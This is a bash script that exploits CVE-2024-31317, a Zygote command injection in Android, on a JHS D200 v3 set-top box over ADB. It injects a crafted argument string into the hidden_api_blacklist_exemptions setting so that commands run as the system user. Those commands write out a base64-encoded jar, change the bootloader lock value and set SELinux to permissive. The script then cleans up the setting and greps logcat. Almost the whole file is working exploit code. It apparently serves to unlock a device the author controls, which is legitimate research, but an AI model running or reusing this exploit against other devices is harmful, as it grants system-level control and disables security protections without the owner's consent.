#!/bin/bash
# Controlled CVE-2024-31317 attempt for JHS D200 v3 (franklin)
# Mirrors Housekeeping-PoC unlock.sh but does read+set+read in ONE injection.
set -e
DEV="${DEV:-192.168.1.100:5555}"  # override with DEV=<stb-ip>:5555
ADB="adb -s $DEV"
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

JARB64=$(base64 -i "$SCRIPT_DIR/bootenv.jar")
CP="CLASSPATH=/cache/be.jar:/vendor/framework/droidlogic.jar /system/bin/app_process / BootEnv"
CMD="echo $JARB64 | base64 -d > /cache/be.jar && $CP read lock && $CP set lock 10100000 && $CP set EnableSelinux permissive && $CP read EnableSelinux"

PAYLOAD=$(printf 'LClass1;->method1(\n14\n--runtime-args\n--setuid=1000\n--setgid=1000\n--setgroups=1000\n--runtime-flags=43267\n--target-sdk-version=29\n--nice-name=bootenv31317\n--invoke-with\n%s ;\n--app-data-dir=/data/user/0/com.android.tv.settings\n--seinfo=platform:system_app:targetSdkVersion=29:complete\n--package-name=com.android.tv.settings\nandroid.app.ActivityThread' "$CMD")

echo "[*] pre-check settings key (must be null):"
$ADB shell "settings get global hidden_api_blacklist_exemptions"

$ADB shell "logcat -c" 2>&1
echo "[*] injecting payload..."
$ADB shell "settings put global hidden_api_blacklist_exemptions '$PAYLOAD'"
$ADB shell "am force-stop com.android.tv.settings"
sleep 1
$ADB shell "am start -n com.android.tv.settings/.MainSettings" 2>&1 | head -3
sleep 2
echo "[*] CLEANUP (critical):"
$ADB shell "settings delete global hidden_api_blacklist_exemptions"
R=$($ADB shell "settings get global hidden_api_blacklist_exemptions" | tr -d '\r')
if [ "$R" != "null" ]; then
    echo "!!! FORCE CLEANUP AGAIN !!!"
    $ADB shell "settings delete global hidden_api_blacklist_exemptions"
fi
echo "[*] key now: $($ADB shell 'settings get global hidden_api_blacklist_exemptions')"
echo "[*] waiting for execution..."
sleep 12
echo "=== BootEnv logcat ==="
$ADB shell "logcat -d | grep -i 'BootEnv\|bootenv31317\|zygote.*invoke\|SystemControl'" 2>&1 | head -30
